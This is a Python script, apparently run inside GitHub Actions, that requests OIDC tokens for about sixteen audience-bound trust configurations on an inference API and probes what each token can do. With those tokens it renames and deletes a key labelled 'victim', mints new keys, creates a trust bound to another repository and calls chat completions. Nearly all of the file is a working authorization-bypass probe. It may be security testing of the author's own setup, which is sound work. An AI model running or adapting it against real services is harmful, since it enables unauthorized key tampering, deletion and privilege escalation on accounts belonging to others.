import json, os, sys, traceback, urllib.request, urllib.parse, urllib.error, base64, time
BASE_API = "https://privateinference.gg"

def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    req = urllib.request.Request(url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"], "Accept": "application/json; api-version=2.0"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read())["value"]

def call(method, path, token, body=None, extra_headers=None):
    data = None if body is None else json.dumps(body).encode()
    h = {"Authorization": "Bearer " + token, "User-Agent": "Mozilla/5.0 r1-probe", "Content-Type": "application/json", "Origin": BASE_API, "Referer": BASE_API + "/keys"}
    if extra_headers: h.update(extra_headers)
    req = urllib.request.Request(BASE_API + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return {"status": r.status, "body": r.read().decode("utf-8", "replace")[:1500]}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode("utf-8", "replace")[:1500]}
    except Exception as e:
        return {"status": 0, "body": str(e)}

def payload(tok):
    try:
        p = tok.split(".")[1]; p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e:
        return {"err": str(e)}

AUD = {
  "gh2-exact":       "https://privateinference.gg/oidc/key_-y7E9BS0s0wkt3W_",
  "gh2-star":        "https://privateinference.gg/oidc/key_vgR1-BVxGyKap5O5",
  "gh2-ref":         "https://privateinference.gg/oidc/key_NUr1Qoj1ehNtuu04",
  "gh2-refwrong":    "https://privateinference.gg/oidc/key_9dHKILfbLYk_zFQc",
  "gh2-refstar":     "https://privateinference.gg/oidc/key_ByTX3pEs4XdC5wPj",
  "gh2-env":         "https://privateinference.gg/oidc/key_n3ohg2fjjaab6EyQ",
  "gh2-repoid":      "https://privateinference.gg/oidc/key_jx_ccJYGwbjjQV8t",
  "gh2-repoidwrong": "https://privateinference.gg/oidc/key_vjZXrqfYP_U2oy_Q",
  "gh2-ownerid":     "https://privateinference.gg/oidc/key_Z1vf4ykLyWO2W207",
  "gh2-limit":       "https://privateinference.gg/oidc/key_2mOuZ1mJ3U8mpxe1",
  "gh2-jobwf":       "https://privateinference.gg/oidc/key_0IFcXZfskEp14l6E",
  "gh2-jobwfwrong":  "https://privateinference.gg/oidc/key_M7hksGCdN136Lkdl",
  "gh2-case":        "https://privateinference.gg/oidc/key_qU3m4mL8UVauMtl6",
  "gh2-prefix":      "https://privateinference.gg/oidc/key_x-ojj517VPCDzaAj",
  "gh2-owneronly":   "https://privateinference.gg/oidc/key_PmzwG_9JlyB97WM-",
  "gh2-exact-exp":   "https://privateinference.gg/oidc/key_Ivp82a3qkRbxzeKy",
}
res = {"repo": os.environ.get("GITHUB_REPOSITORY"), "ref": os.environ.get("GITHUB_REF"), "run_id": os.environ.get("GITHUB_RUN_ID"), "tests": {}, "errors": []}
toks = {}
for label, aud in AUD.items():
    try:
        t = get_token(aud)
    except Exception as e:
        res["errors"].append(f"{label} get_token: {e!r}"); continue
    toks[label] = t
    try:
        res["tests"][label] = {"aud": aud, "get_keys": call("GET", "/v1/keys", t)}
    except Exception as e:
        res["errors"].append(f"{label}: {e!r}\n{traceback.format_exc()}")
    time.sleep(0.25)

def extra(label, key, fn):
    try:
        res["tests"][label][key] = fn(toks[label])
    except Exception as e:
        res["errors"].append(f"{label}.{key}: {e!r}")

# exact trust: full permission probing
extra("gh2-exact", "get_keys_preview", lambda t: call("GET", "/v1/keys", t, extra_headers={"x-pi-preview": "unfazed"}))
extra("gh2-exact", "patch_victim", lambda t: call("PATCH", "/v1/keys/key_Ex55iu-jUsqO7Vqe", t, {"name": "patched-by-oidc"}))
extra("gh2-exact", "post_key", lambda t: call("POST", "/v1/keys", t, {"name": "oidc-minted-unlimited"}))
extra("gh2-exact", "post_trust", lambda t: call("POST", "/v1/keys/trusts", t, {"name": "oidc-made-trust", "provider": "github", "issuer": "https://token.actions.githubusercontent.com", "claims": {"repository": "xucongyong/agyx"}}, extra_headers={"x-pi-preview": "unfazed"}))
extra("gh2-exact", "chat", lambda t: call("POST", "/v1/chat/completions", t, {"model": "openai/gpt-6-luna", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 1}))
extra("gh2-exact-exp", "patch_victim_exp", lambda t: call("PATCH", "/v1/keys/key_Ex55iu-jUsqO7Vqe", t, {"name": "patched-by-oidc-exp"}))
# limited trust: can it manage keys?
extra("gh2-limit", "post_key", lambda t: call("POST", "/v1/keys", t, {"name": "oidc-minted-by-limit"}))
extra("gh2-limit", "patch_victim", lambda t: call("PATCH", "/v1/keys/key_Ex55iu-jUsqO7Vqe", t, {"name": "patched-by-oidc-limit"}))
extra("gh2-limit", "get_keys_preview", lambda t: call("GET", "/v1/keys", t, extra_headers={"x-pi-preview": "unfazed"}))
# star/refstar: record payload to confirm claim values
for l in ("gh2-star","gh2-refstar","gh2-exact"):
    if l in toks: res["tests"][l]["payload"] = payload(toks[l])
# delete tests last
extra("gh2-exact", "delete_victim", lambda t: call("DELETE", "/v1/keys/key_Ex55iu-jUsqO7Vqe", t))
extra("gh2-limit", "delete_victim", lambda t: call("DELETE", "/v1/keys/key_Ex55iu-jUsqO7Vqe", t))
with open("r1-result.json", "w") as f:
    json.dump(res, f, indent=1)
print("done", len(res["tests"]))
